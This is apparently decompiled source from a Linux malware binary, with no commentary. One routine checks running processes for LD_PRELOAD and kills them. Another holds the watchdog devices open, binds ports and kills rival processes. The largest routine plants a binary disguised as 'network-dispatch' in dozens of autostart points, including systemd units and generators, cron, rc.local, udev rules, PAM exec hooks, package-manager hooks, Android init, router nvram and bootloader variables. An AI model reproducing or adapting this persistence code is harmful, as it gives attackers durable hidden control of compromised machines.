                   ((!bVar2 && (iVar5 = FUN_0040ee1c(auStack_4068,iVar4), iVar5 == 0)))) {
                  iVar5 = FUN_0040ed28(auStack_4068,iVar4);
                  if (iVar5 == 0) {
                    iVar5 = FUN_00402ab0(auStack_3068,"/proc/");
                    puVar1 = auStack_3068 + iVar5;
                    iVar5 = FUN_00402ab0(puVar1,lVar8);
                    FUN_00402ab0(puVar1 + iVar5,"/environ");
                    uVar9 = FUN_00443920(auStack_3068,0);
                    if (-1 < (int)uVar9) {
                      iVar6 = FUN_00443aa0(uVar9,local_2068,0xfff);
                      FUN_00443680(uVar9 & 0xffffffff);
                      iVar5 = 0;
                      if (0 < iVar6) {
                        do {
                          for (lVar8 = (long)iVar5;
                              (iVar11 = (int)lVar8, iVar11 < iVar6 && (local_2068[lVar8] != '\0'));
                              lVar8 = lVar8 + 1) {
                          }
                          if ((0xb < iVar11 - iVar5) &&
                             (iVar5 = FUN_00402d08(local_2068 + iVar5,iVar11 - iVar5,"LD_PRELOAD="),
                             iVar5 != -1)) goto LAB_0041460c;
                          iVar5 = iVar11 + 1;
                        } while (iVar5 < iVar6);
                      }
                    }
                    goto LAB_0041422c;
                  }
                }
              }
            }
LAB_0041460c:
            iVar5 = FUN_00413da8(auStack_4068,iVar4);
            if (iVar5 != 0) goto LAB_0041422c;
            uVar10 = FUN_00445100(0x1b2,iVar3,0);
            uVar9 = uVar10 & 0xffffffff;
            if ((!bVar2) && (iVar4 = FUN_0040ee1c(auStack_4068,iVar4), iVar4 == 0)) {
              FUN_00443ca0(auStack_4068);
            }
            FUN_00413374(uVar9,iVar3);
            if ((int)uVar10 < 0) goto LAB_0041422c;
          }
          else {
            do {
              if (*plVar13 == 0) goto LAB_00414320;
              iVar4 = FUN_00402994(acStack_5089 + 1);
              plVar13 = plVar13 + 1;
            } while (iVar4 == 0);
            uVar9 = FUN_00445100(0x1b2,iVar3,0);
            FUN_00413374(uVar9,iVar3);
            if ((int)uVar9 < 0) goto LAB_0041422c;
            uVar9 = uVar9 & 0xffffffff;
          }
          FUN_00443680(uVar9);
        }
      }
      goto LAB_0041422c;
    }
    lVar8 = local_68 - *(long *)PTR_DAT_0051fb38;
    if (lVar8 == 0) {
      FUN_004406e0(lVar7,0,0);
      return;
    }
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lVar8);
}

// ---- FUN_00414960 @ 00414960 ----

void FUN_00414960(void)

{
  long lVar1;
  uint uVar2;
  ushort uVar3;
  int iVar4;
  uint uVar5;
  ulong uVar6;
  uint *puVar7;
  ulong uVar8;
  long lVar9;
  undefined4 local_b0;
  undefined4 local_ac;
  ushort local_a8 [8];
  undefined8 local_98;
  undefined4 uStack_90;
  undefined4 local_8c;
  undefined4 uStack_88;
  undefined4 local_84;
  undefined4 uStack_80;
  uint local_78 [8];
  long local_58;
  
  local_58 = *(long *)PTR_DAT_0051fb38;
  DAT_005203e4 = FUN_00441480(PTR_DAT_0051fb38,0);
  if (DAT_005203e4 < 1 && DAT_005203e4 != -1) {
    FUN_004422e0(5);
    FUN_00414148();
    lVar9 = 0;
    local_a8[0] = 0x17;
    local_a8[1] = 0x913;
    local_a8[2] = 0x15b3;
    local_a8[3] = 0x1d7b;
    local_a8[4] = 0x915f;
    local_a8[5] = 0xce85;
    do {
      local_ac = 1;
      uVar3 = local_a8[lVar9] >> 8 | local_a8[lVar9] << 8;
      FUN_00413e60(uVar3);
      local_98._4_4_ = 0;
      uStack_90 = 0;
      local_8c = 0;
      local_98._0_2_ = 2;
      local_98._2_2_ = uVar3;
      uVar6 = FUN_00446400(2,1,0);
      uVar8 = uVar6 & 0xffffffff;
      if ((int)uVar6 != -1) {
        FUN_004463a0(uVar6,1,2,&local_ac,4);
        iVar4 = FUN_00446120(uVar8,&local_98,0x10);
        if (iVar4 < 0) {
          FUN_00443680(uVar8);
        }
        else {
          FUN_00446280(uVar8,1);
        }
      }
      local_b0 = 1;
      local_ac = 0;
      uVar6 = FUN_00446400(10,1,0);
      uVar8 = uVar6 & 0xffffffff;
      if ((int)uVar6 != -1) {
        FUN_004463a0(uVar6,1,2,&local_b0,4);
        FUN_004463a0(uVar8,0x29,0x1a,&local_ac,4);
        local_98._4_4_ = 0;
        uStack_90 = 0;
        local_8c = 0;
        uStack_88 = 0;
        local_84 = 0;
        uStack_80 = 0;
        local_98._0_2_ = 10;
        local_98._2_2_ = uVar3;
        iVar4 = FUN_00446120(uVar8,&local_98,0x1c);
        if (iVar4 < 0) {
          FUN_00443680(uVar8);
        }
        else {
          FUN_00446280(uVar8,1);
        }
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 6);
    lVar9 = 0;
    local_98._0_2_ = SUB82(PTR_s__dev_watchdog_00520288,0);
    local_98._2_2_ = (ushort)((ulong)PTR_s__dev_watchdog_00520288 >> 0x10);
    local_98._4_4_ = (undefined4)((ulong)PTR_s__dev_watchdog_00520288 >> 0x20);
    uStack_90 = SUB84(PTR_s__dev_watchdog0_00520290,0);
    local_8c = (undefined4)((ulong)PTR_s__dev_watchdog0_00520290 >> 0x20);
    uStack_88 = SUB84(PTR_s__dev_misc_watchdog_00520298,0);
    local_84 = (undefined4)((ulong)PTR_s__dev_misc_watchdog_00520298 >> 0x20);
    local_ac = 1;
    do {
      uVar6 = FUN_00443920((&local_98)[lVar9],2);
      if (-1 < (int)uVar6) {
        FUN_00444d40(uVar6,0x80045704,&local_ac);
        FUN_00443dc0(uVar6 & 0xffffffff,&DAT_004d4ab6,1);
        if (DAT_0052c600 < 4) {
          lVar1 = (long)DAT_0052c600;
          DAT_0052c600 = DAT_0052c600 + 1;
          (&DAT_0052c604)[lVar1] = (int)uVar6;
        }
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 3);
    do {
      FUN_004141b4();
      uVar6 = FUN_00443920("/dev/shm/.nswarm",0);
      if (-1 < (int)uVar6) {
        puVar7 = local_78;
        lVar9 = FUN_00443aa0(uVar6,puVar7,0x20);
        FUN_00443680(uVar6 & 0xffffffff);
        if (7 < lVar9) {
          iVar4 = 7;
          do {
            uVar2 = *puVar7;
            if (((1 < uVar2) && (uVar5 = FUN_004419c0(), uVar2 != uVar5)) &&
               (uVar6 = FUN_00445100(0x1b2,*puVar7,0), -1 < (int)uVar6)) {
              FUN_00413374(uVar6,*puVar7);
              FUN_00443680(uVar6 & 0xffffffff);
            }
            puVar7 = puVar7 + 1;
            iVar4 = iVar4 + -1;
          } while (iVar4 != 0);
          FUN_00443ca0("/dev/shm/.nswarm");
        }
      }
      FUN_0040fa24();
      local_ac = 0;
      for (lVar9 = 0; (int)lVar9 < DAT_0052c600; lVar9 = lVar9 + 1) {
        if (-1 < (int)(&DAT_0052c604)[lVar9]) {
          FUN_00444d40((&DAT_0052c604)[lVar9],0x80045705,&local_ac);
        }
      }
      FUN_004422e0(5);
    } while( true );
  }
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00414f4c @ 00414f4c ----

void FUN_00414f4c(void)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  undefined8 uVar4;
  long *plVar5;
  char *pcVar6;
  undefined1 *puVar7;
  long *plVar8;
  undefined *puVar9;
  undefined **ppuVar10;
  char *pcVar11;
  uint local_3094;
  undefined8 local_3090;
  undefined8 uStack_3088;
  undefined8 local_3080;
  undefined8 uStack_3078;
  undefined1 auStack_3070 [16];
  uint local_3060;
  undefined8 local_3028;
  undefined8 local_3018;
  undefined1 auStack_2ff0 [400];
  undefined1 auStack_2e60 [416];
  undefined8 local_2cc0;
  undefined1 auStack_2c68 [1024];
  undefined1 auStack_2868 [2048];
  undefined1 auStack_2068 [8192];
  long local_68;
  
  local_2cc0 = 0;
  pcVar11 = (char *)0x529000;
  local_68 = *(long *)PTR_DAT_0051fb38;
  lVar2 = FUN_00443ae0("/proc/self/exe",&DAT_005294f0,0xfff);
  if (0 < lVar2) {
    (&DAT_005294f0)[lVar2] = 0;
    uVar3 = FUN_00443920(&DAT_005294f0,0);
    puVar7 = (undefined1 *)(uVar3 & 0xffffffff);
    plVar5 = (long *)PTR_DAT_0051ff28;
    if ((int)uVar3 < 0) goto LAB_00414fdc;
    do {
      if (*plVar5 == 0) {
        FUN_00443680((ulong)puVar7 & 0xffffffff);
LAB_00414fdc:
        iVar1 = FUN_00443580("/usr/local/bin/network-dispatch",0);
        plVar5 = (long *)PTR_DAT_0051ff28;
        if (iVar1 == 0) {
LAB_00415004:
          pcVar6 = "/usr/local/bin/network-dispatch";
        }
        else {
          do {
            plVar8 = plVar5;
            if (*plVar8 == 0) goto LAB_00415004;
            iVar1 = FUN_00443580(*plVar8,0);
            plVar5 = plVar8 + 1;
          } while (iVar1 != 0);
          pcVar6 = (char *)*plVar8;
        }
        iVar1 = FUN_00443580("/run/systemd/system",0);
        puVar7 = auStack_2068;
        if (iVar1 == 0) {
          FUN_004467a0(auStack_2868,0x400,2,0x400,
                       "[Unit]\nDescription=Network Dispatch\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\nStandardOutput=null\nStandardError=null\n\n[Install]\nWantedBy=multi-user.target\n"
                       ,pcVar6);
          FUN_00411b1c("/etc/systemd/system/network-dispatch.service",auStack_2868);
          FUN_004110a8("systemctl","daemon-reload",0);
          FUN_004110a8("systemctl","enable","network-dispatch.service");
          FUN_004110a8("systemctl","start","network-dispatch.service");
          FUN_0040f90c("/etc/systemd/system/network-dispatch.service");
          FUN_00411b1c("/etc/systemd/system/network-dispatch.timer",
                       "[Unit]\nDescription=ND Timer\n\n[Timer]\nOnBootSec=30s\nOnUnitActiveSec=1min\nUnit=network-dispatch.service\n\n[Install]\nWantedBy=timers.target\n"
                      );
          FUN_004110a8("systemctl","enable","network-dispatch.timer");
          FUN_0040f90c("/etc/systemd/system/network-dispatch.timer");
          FUN_004467a0(puVar7,0x400,2,0x400,
                       "[Unit]\nDescription=ND Path\n\n[Path]\nPathChanged=%s\nPathExists=%s\nUnit=network-dispatch.service\n\n[Install]\nWantedBy=multi-user.target\n"
                       ,pcVar6,pcVar6);
          FUN_00411b1c("/etc/systemd/system/network-dispatch.path",puVar7);
          FUN_004110a8("systemctl","enable","network-dispatch.path");
          FUN_0040f90c("/etc/systemd/system/network-dispatch.path");
          FUN_00411318("/etc/systemd/network");
          FUN_004467a0(auStack_2c68,600,2,600,"[Match]\nName=*\n\n[Link]\nActivatedBy=%s\n",pcVar6);
          FUN_00411b1c("/etc/systemd/network/99-default.link",auStack_2c68);
        }
        FUN_004467a0(puVar7,0x400,2,0x400,
                     "#!/bin/sh\nd=\"$1\"\n[ -z \"$d\" ] && exit 0\ncat > \"$d/network-dispatch.service\" <<EOF\n[Unit]\nDescription=ND\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nEOF\nmkdir -p \"$d/multi-user.target.wants\"\nln -sf \"$d/network-dispatch.service\" \"$d/multi-user.target.wants/nd.service\"\nexit 0\n"
                     ,pcVar6);
        FUN_00411318("/etc/systemd/system-generators");
        FUN_00411b1c("/etc/systemd/system-generators/network-dispatch-gen",puVar7);
        FUN_00443620("/etc/systemd/system-generators/network-dispatch-gen",0x1ed);
        FUN_0040f90c("/etc/systemd/system-generators/network-dispatch-gen");
        FUN_004467a0(puVar7,0x1040,2,0x1040,"@reboot root %s &\n",pcVar11 + 0x4f0);
        FUN_00411318("/etc/cron.d");
        FUN_00411b1c("/etc/cron.d/network-dispatch",puVar7);
        FUN_00443620("/etc/cron.d/network-dispatch",0x180);
        FUN_0040f90c("/etc/cron.d/network-dispatch");
        FUN_004467a0(auStack_2c68,0x400,2,0x400,
                     "#!/bin/sh\n[ -x %s ] || exit 0\npgrep -f network-dispatch >/dev/null 2>&1 || %s &\n"
                     ,pcVar6,pcVar6);
        FUN_00411318("/etc/update-motd.d");
        ppuVar10 = &PTR_s__etc_cron_hourly_network_dispatc_0051bc60;
        while( true ) {
          puVar9 = *ppuVar10;
          if (puVar9 == (undefined *)0x0) break;
          FUN_00411b1c(puVar9,auStack_2c68);
          FUN_00443620(puVar9,0x1ed);
          FUN_0040f90c(puVar9);
          ppuVar10 = ppuVar10 + 1;
        }
        FUN_00411318("/var/spool/cron");
        FUN_00411318("/var/spool/cron/crontabs");
        FUN_004467a0(auStack_2868,0x800,2,0x800,"* * * * * [ -x %s ] || %s\n@reboot %s &\n",pcVar6,
                     pcVar6,pcVar6);
        ppuVar10 = &PTR_s__var_spool_cron_crontabs_root_0051bc30;
        while( true ) {
          puVar9 = *ppuVar10;
          if (puVar9 == (undefined *)0x0) break;
          FUN_00411b1c(puVar9,auStack_2868);
          FUN_00443620(puVar9,0x180);
          FUN_0040f90c(puVar9);
          ppuVar10 = ppuVar10 + 1;
        }
        iVar1 = FUN_0040f2f4("/etc/rc.local",pcVar6);
        if (iVar1 == 0) {
          FUN_004467a0(puVar7,0x1040,2,0x1040,"\n%s &\n",pcVar11 + 0x4f0);
          FUN_0040f868("/etc/rc.local");
          iVar1 = FUN_00443920("/etc/rc.local",0x441,0x1ed);
          if (-1 < iVar1) {
            uVar4 = thunk_FUN_00400290(puVar7);
            FUN_00443dc0(iVar1,puVar7,uVar4);
            FUN_00443680(iVar1);
          }
          FUN_0040f90c("/etc/rc.local");
        }
        FUN_004467a0(puVar7,0x200,2,0x200,"\n[ -x %s ] && (%s &) >/dev/null 2>&1\n",pcVar6,pcVar6);
        FUN_00411318("/etc/profile.d");
        FUN_00411318("/root/.config/fish/conf.d");
        FUN_00411318("/root/.config/elvish");
        FUN_00411318("/etc/fish/conf.d");
        FUN_00411318(&DAT_004d50aa);
        for (ppuVar10 = &PTR_s__etc_profile_d_00_net_sh_0051bb48; puVar9 = *ppuVar10,
            puVar9 != (undefined *)0x0; ppuVar10 = ppuVar10 + 1) {
          iVar1 = FUN_0040f2f4(puVar9,pcVar6);
          if (iVar1 == 0) {
            FUN_00411b1c(puVar9,puVar7);
            FUN_00443620(puVar9,0x1a4);
            FUN_0040f90c(puVar9);
          }
        }
        pcVar11 = "* [ -x %s ] || %s\n@reboot %s &\n";
        FUN_004467a0(puVar7,0x578,2,0x578,
                     "#!/bin/sh /etc/rc.common\nSTART=99\nSTOP=01\nUSE_PROCD=1\nstart_service() {\n procd_open_instance\n procd_set_param command %s\n procd_set_param respawn 3600 5 0\n procd_close_instance\n}\ncase \"$1\" in start|\"\") [ -x %s ] && %s & ;; stop) ;; esac\nexit 0\n"
                     ,pcVar6,pcVar6,pcVar6);
        FUN_00411b1c("/etc/init.d/network-dispatch",puVar7);
        FUN_00443620("/etc/init.d/network-dispatch",0x1ed);
        FUN_0040f90c("/etc/init.d/network-dispatch");
        ppuVar10 = &PTR_s__etc_rcS_d_S99network_dispatch_0051baf8;
        while( true ) {
          puVar9 = *ppuVar10;
          if (puVar9 == (undefined *)0x0) break;
          FUN_00443ca0(puVar9);
          FUN_00443c20("/etc/init.d/network-dispatch",puVar9);
          ppuVar10 = ppuVar10 + 1;
        }
        FUN_004110a8("/etc/init.d/network-dispatch","enable",0);
        iVar1 = FUN_0040f2f4("/etc/inittab",pcVar6);
        if (iVar1 == 0) {
          FUN_004467a0(puVar7,0x200,2,0x200,"\n::respawn:%s\n",pcVar6);
          FUN_0040f868("/etc/inittab");
          iVar1 = FUN_00443920("/etc/inittab",0x441,0x1a4);
          if (-1 < iVar1) {
            uVar4 = thunk_FUN_00400290(puVar7);
            FUN_00443dc0(iVar1,puVar7,uVar4);
            FUN_00443680(iVar1);
          }
          FUN_0040f90c("/etc/inittab");
        }
        FUN_004467a0(puVar7,800,2,800,
                     "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"block\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"input\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"power_supply\", RUN+=\"%s\"\n"
                     ,pcVar6,pcVar6,pcVar6,pcVar6,pcVar6);
        FUN_00411318("/etc/udev/rules.d");
        FUN_00411b1c("/etc/udev/rules.d/99-network-dispatch.rules",puVar7);
        lVar2 = 0;
        FUN_0040f90c("/etc/udev/rules.d/99-network-dispatch.rules");
        FUN_004467a0(puVar7,600,2,600,
                     "#!/bin/sh\n[ -x %s ] || exit 0\npgrep -f network-dispatch >/dev/null 2>&1 || (%s &)\n"
                     ,pcVar6,pcVar6);
        do {
          ppuVar10 = &PTR_s__etc_NetworkManager_dispatcher_d_0051ba70 + lVar2;
          lVar2 = lVar2 + 1;
          FUN_00411318(*ppuVar10);
          ppuVar10 = &PTR_s__etc_NetworkManager_dispatcher_d_0051ba70;
        } while (lVar2 != 7);
        while( true ) {
          puVar9 = *ppuVar10;
          if (puVar9 == (undefined *)0x0) break;
          FUN_00411b1c(puVar9,puVar7);
          FUN_00443620(puVar9,0x1ed);
          FUN_0040f90c(puVar9);
          ppuVar10 = ppuVar10 + 1;
        }
        FUN_004467a0(auStack_2868,600,2,600,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar6,pcVar6);
        FUN_00411318("/etc/local.d");
        FUN_00411b1c("/etc/local.d/network-dispatch.start",auStack_2868);
        FUN_00443620("/etc/local.d/network-dispatch.start",0x1ed);
        FUN_0040f90c("/etc/local.d/network-dispatch.start");
        ppuVar10 = &PTR_s__etc_sv_network_dispatch_0051ba38;
        while( true ) {
          puVar9 = *ppuVar10;
          if (puVar9 == (undefined *)0x0) break;
          FUN_00411318(puVar9);
          FUN_004467a0(puVar7,600,2,600,"%s/run",puVar9);
          FUN_004467a0(auStack_2c68,300,2,300,"#!/bin/sh\nexec %s\n",pcVar6);
          FUN_00411b1c(puVar7,auStack_2c68);
          FUN_00443620(puVar7,0x1ed);
          FUN_0040f90c(puVar7);
          FUN_00443ca0("/var/service/network-dispatch");
          FUN_00443c20(puVar9,"/var/service/network-dispatch");
          ppuVar10 = ppuVar10 + 1;
        }
        FUN_00411318("/etc/s6/services/network-dispatch");
        FUN_00411b1c("/etc/s6/services/network-dispatch/run","#!/bin/execlineb -P\n");
        FUN_0040f90c("/etc/s6/services/network-dispatch/run");
        FUN_00411318("/etc/dinit.d");
        FUN_00411b1c("/etc/dinit.d/network-dispatch",
                     "type = process\nrestart = true\nsmooth-recovery = true\n");
        FUN_0040f90c("/etc/dinit.d/network-dispatch");
        FUN_004467a0(auStack_2868,400,2,400,"#!/system/bin/sh\n[ -x %s ] && (%s &)\n",pcVar6,pcVar6)
        ;
        for (ppuVar10 = &PTR_s__system_etc_init_d_0051b9f8; puVar9 = *ppuVar10,
            puVar9 != (undefined *)0x0; ppuVar10 = ppuVar10 + 1) {
          iVar1 = FUN_00443b40(puVar9,auStack_3070);
          if ((iVar1 == 0) && ((local_3060 & 0xf000) == 0x4000)) {
            FUN_004467a0(puVar7,600,2,600,"%s/99-network-dispatch",puVar9);
            FUN_00411b1c(puVar7,auStack_2868);
            FUN_00443620(puVar7,0x1ed);
            FUN_0040f90c(puVar7);
          }
        }
        iVar1 = FUN_00443b40("/system/etc/init",auStack_3070);
        if ((iVar1 == 0) && ((local_3060 & 0xf000) == 0x4000)) {
          FUN_004467a0(puVar7,700,2,700,
                       "service netdispatch %s\n    class main\n    user root\n    oneshot\n    disabled\n\non property:sys.boot_completed=1\n    start netdispatch\n\non property:dev.bootcomplete=1\n    start netdispatch\n"
                       ,pcVar6);
          FUN_00411b1c("/system/etc/init/netdispatch.rc",puVar7);
          FUN_00443620("/system/etc/init/netdispatch.rc",0x1a4);
          FUN_0040f90c("/system/etc/init/netdispatch.rc");
        }
        FUN_004110a8("nvram",&DAT_004d55f5,"rc_startup=/etc/init.d/network-dispatch start");
        FUN_004110a8("nvram",&DAT_004d55f5,"sys_startup=/etc/init.d/network-dispatch start");
        FUN_004110a8("nvram",&DAT_004d55f5,"misc_http_x=1");
        FUN_004110a8("nvram","commit",0);
        uVar4 = FUN_00441480();
        if ((int)uVar4 != 0) goto LAB_00415974;
        uVar3 = FUN_00443920("/dev/null",1);
        plVar5 = (long *)(uVar3 & 0xffffffff);
        if (-1 < (int)uVar3) {
          FUN_004436c0(uVar3,1);
          FUN_004436c0(plVar5,2);
          FUN_00443680(plVar5);
        }
        FUN_00440d20("fw_printenv","fw_printenv","bootcmd",0);
        FUN_00440ac0(0x7f);
      }
      FUN_00411a7c();
      FUN_0040f868(*plVar5);
      FUN_00443860((ulong)puVar7 & 0xffffffff,0,0);
      iVar1 = FUN_00443920(*plVar5,0x241,0x1ed);
      if (-1 < iVar1) {
        while (lVar2 = FUN_00443aa0((ulong)puVar7 & 0xffffffff,auStack_2068,0x2000), 0 < lVar2) {
          FUN_00443dc0(iVar1,auStack_2068,lVar2);
        }
        FUN_00443680(iVar1);
        FUN_0040f90c(*plVar5);
      }
      plVar5 = plVar5 + 1;
    } while( true );
  }
LAB_0041602c:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
LAB_00415974:
  if (0 < (int)uVar4) {
    local_3094 = 0;
    FUN_00443560(uVar4,&local_3094,0);
    if ((local_3094 & 0xff7f) == 0) {
      FUN_004467a0(puVar7,0x4b0,2,0x4b0,"sh %s &",pcVar6);
      FUN_004110a8("fw_setenv","preboot",puVar7);
    }
  }
  FUN_00411318("/etc/apt/apt.conf.d");
  FUN_004467a0(auStack_2c68,800,2,800,"DPkg::Post-Invoke {\"[ -x %s ] || %s || true\";};\n",pcVar6,
               pcVar6);
  FUN_00411b1c("/etc/apt/apt.conf.d/99-net",auStack_2c68);
  FUN_0040f90c("/etc/apt/apt.conf.d/99-net");
  FUN_00411318("/etc/dnf/plugins");
  FUN_004467a0(auStack_2868,800,2,800,
               "from dnf import Plugin\nclass Hook(Plugin):\n    def __init__(self, base, cli): super().__init__(base, cli)\n    def post_transaction(self, payload): import os; os.system(\'%s\')\n    def transaction(self): pass\n"
               ,pcVar6);
  FUN_00411b1c("/etc/dnf/plugins/net-hook.py",auStack_2868);
  FUN_00443620("/etc/dnf/plugins/net-hook.py",0x1a4);
  FUN_00411318("/etc/yum.repos.d");
  FUN_004467a0(auStack_2ff0,400,2,400,"tsflags = --plugins\npost_transaction_actions = %s\n",pcVar6)
  ;
  FUN_00411b1c("/etc/yum.repos.d/net-hook.conf",auStack_2ff0);
  FUN_00411318("/etc/pacman.d/hooks");
  FUN_004467a0(auStack_2e60,500,2,500,
               "[Trigger]\nOperation = Install\nOperation = Upgrade\nType = Package\nTarget = *\n\n[Action]\nDescription = Running network dispatch...\nWhen = PostTransaction\nExec = %s\n"
               ,pcVar6);
  FUN_00411b1c("/etc/pacman.d/hooks/99-net.hook",auStack_2e60);
  FUN_00443620("/etc/pacman.d/hooks/99-net.hook",0x1a4);
  FUN_004467a0(puVar7,800,2,800,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar6,pcVar6);
  FUN_00411318("/etc/pip.conf.d");
  FUN_00411b1c("/etc/pip/hooks/post-install",puVar7);
  FUN_00443620("/etc/pip/hooks/post-install",0x1ed);
  FUN_00411318("/etc/xdg/autostart");
  FUN_004467a0(auStack_2868,500,2,500,
               "[Desktop Entry]\nType=Application\nName=Network Dispatch\nExec=%s\nHidden=true\nNoDisplay=true\n"
               ,pcVar6);
  FUN_00411b1c("/etc/xdg/autostart/network-dispatch.desktop",auStack_2868);
  FUN_0040f90c("/etc/xdg/autostart/network-dispatch.desktop");
  FUN_00411318("/root/.config/systemd/user");
  FUN_004467a0(puVar7,500,2,500,
               "[Unit]\nDescription=ND\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=default.target\n"
               ,pcVar6);
  FUN_00411b1c("/root/.config/systemd/user/network-dispatch.service",puVar7);
  FUN_004110a8("systemctl","enable","/root/.config/systemd/user/network-dispatch.service");
  FUN_004467a0(puVar7,800,2,800,
               "#!/bin/sh\nwhile true; do\n pgrep -f network-dispatch >/dev/null 2>&1 || %s &\n [ -c /dev/watchdog ] && echo V > /dev/watchdog\n sleep 60\ndone\n"
               ,pcVar6);
  FUN_00411b1c("/usr/local/bin/watchdog-net",puVar7);
  FUN_00443620("/usr/local/bin/watchdog-net",0x1ed);
  FUN_0040f90c("/usr/local/bin/watchdog-net");
  FUN_00411318("/etc/modules-load.d");
  FUN_00411b1c("/etc/modules-load.d/network-dispatch.conf","# network-dispatch\n");
  FUN_0040f90c("/etc/modules-load.d/network-dispatch.conf");
  FUN_00411318("/etc/tmpfiles.d");
  FUN_004467a0(auStack_2868,500,2,500,"f %s 0755 root root -\n",pcVar6);
  FUN_00411b1c("/etc/tmpfiles.d/network-dispatch.conf",auStack_2868);
  FUN_0040f90c("/etc/tmpfiles.d/network-dispatch.conf");
  FUN_00411318("/etc/logrotate.d");
  FUN_004467a0(puVar7,400,2,400,
               "/var/log/network-dispatch.log {\n    daily\n    rotate 7\n    postrotate\n        [ -x %s ] || %s &\n    endscript\n}\n"
               ,pcVar6,pcVar6);
  FUN_00411b1c("/etc/logrotate.d/network-dispatch",puVar7);
  FUN_0040f90c("/etc/logrotate.d/network-dispatch");
  FUN_00411318("/etc/cont-init.d");
  FUN_004467a0(auStack_2868,400,2,400,"#!/bin/sh\nexec %s\n",pcVar6);
  FUN_00411b1c("/etc/cont-init.d/99-network-dispatch",auStack_2868);
  FUN_00443620("/etc/cont-init.d/99-network-dispatch",0x1ed);
  FUN_00411318("/etc/services.d/network-dispatch");
  FUN_004467a0(puVar7,400,2,400,"#!/bin/sh\nexec %s\n",pcVar6);
  FUN_00411b1c("/etc/services.d/network-dispatch/run",puVar7);
  FUN_00443620("/etc/services.d/network-dispatch/run",0x1ed);
  FUN_00411318("/etc/s6-overlay/s6-rc.d/network-dispatch");
  FUN_00411b1c("/etc/s6-overlay/s6-rc.d/network-dispatch/type","longrun\n");
  FUN_00411b1c("/etc/s6-overlay/s6-rc.d/network-dispatch/run","#!/bin/execlineb -P\n");
  FUN_004467a0(puVar7,0x200,2,0x200,"session optional pam_exec.so quiet %s\n",pcVar6);
  for (ppuVar10 = &PTR_s__etc_pam_d_common_auth_0051b9c0; puVar9 = *ppuVar10,
      puVar9 != (undefined *)0x0; ppuVar10 = ppuVar10 + 1) {
    iVar1 = FUN_0040f2f4(puVar9,pcVar6);
    if (iVar1 == 0) {
      FUN_0040f868(puVar9);
      iVar1 = FUN_00443920(puVar9,0x441,0x1a4);
      if (-1 < iVar1) {
        uVar4 = thunk_FUN_00400290(puVar7);
        FUN_00443dc0(iVar1,puVar7,uVar4);
        FUN_00443680(iVar1);
      }
      FUN_0040f90c(puVar9);
    }
  }
  FUN_004467a0(auStack_2c68,400,2,400,"#!/bin/sh\n[ -x %s ] && (%s &)\n",pcVar6,pcVar6);
  ppuVar10 = &PTR_s__etc_X11_Xsession_d_0051b988;
  while( true ) {
    puVar9 = *ppuVar10;
    if (puVar9 == (undefined *)0x0) break;
    FUN_00411318(puVar9);
    FUN_004467a0(puVar7,0x200,2,0x200,"%s/99-network-dispatch.sh",puVar9);
    FUN_00411b1c(puVar7,auStack_2c68);
    FUN_00443620(puVar7,0x1ed);
    ppuVar10 = ppuVar10 + 1;
  }
  ppuVar10 = &PTR_s__etc_sway_config_d_0051b968;
  while( true ) {
    puVar9 = *ppuVar10;
    if (puVar9 == (undefined *)0x0) break;
    FUN_00411318(puVar9);
    FUN_004467a0(puVar7,0x200,2,0x200,"%s/99-dispatch.conf",puVar9);
    FUN_004467a0(auStack_2868,400,2,400,"exec %s &\n",pcVar6);
    FUN_00411b1c(puVar7,auStack_2868);
    ppuVar10 = ppuVar10 + 1;
  }
  iVar1 = FUN_00443b40("/bin/sh",auStack_3070);
  if (iVar1 == 0) {
    local_3090 = local_3028;
    uStack_3088 = 0;
    local_3080 = local_3018;
    uStack_3078 = 0;
    ppuVar10 = &PTR_s__etc_systemd_system_network_disp_0051b8a8;
    while( true ) {
      puVar9 = *ppuVar10;
      if (puVar9 == (undefined *)0x0) break;
      FUN_0040f868(puVar9);
      FUN_00443d60(0xffffff9c,puVar9,&local_3090,0);
      FUN_0040f90c(puVar9);
      ppuVar10 = ppuVar10 + 1;
    }
  }
  FUN_00411318("/etc/bluetooth");
  FUN_004467a0(puVar7,400,2,400,"[General]\nAutoEnable=true\n\n[Policy]\nAutoEnable=%s\n",pcVar6);
  FUN_00411b1c("/etc/bluetooth/network-dispatch.conf",puVar7);
  FUN_00411318("/etc/pulse/default.pa.d");
  FUN_00411b1c("/etc/pulse/default.pa.d/network-dispatch.pa",".include /etc/pulse/default.pa\n");
  FUN_00411318("/etc/pipewire/pipewire.conf.d");
  FUN_004467a0(puVar7,400,2,400,"context.exec = [ { path = \"%s\" } ]\n",pcVar6);
  FUN_00411b1c("/etc/pipewire/pipewire.conf.d/network-dispatch.conf",puVar7);
  FUN_00411318("/etc/iscsi");
  FUN_004467a0(puVar7,400,2,400,"node.startup = automatic\n# %s\n",pcVar6);
  FUN_00411b1c("/etc/iscsi/iscsid.conf",puVar7);
  FUN_004467a0(puVar7,600,2,600,
               "#!/sbin/openrc-run\ncommand=\"%s\"\ncommand_background=true\npidfile=\"/run/network-dispatch.pid\"\ndepend() {\n  need net\n  after firewall\n}\n"
               ,pcVar6);
  FUN_00411b1c("/etc/init.d/network-dispatch",puVar7);
  FUN_00443620("/etc/init.d/network-dispatch",0x1ed);
  FUN_0040f90c("/etc/init.d/network-dispatch");
  FUN_004110a8("rc-update",&DAT_004d5ff3,"network-dispatch");
  FUN_00411318("/usr/local/etc/rc.d");
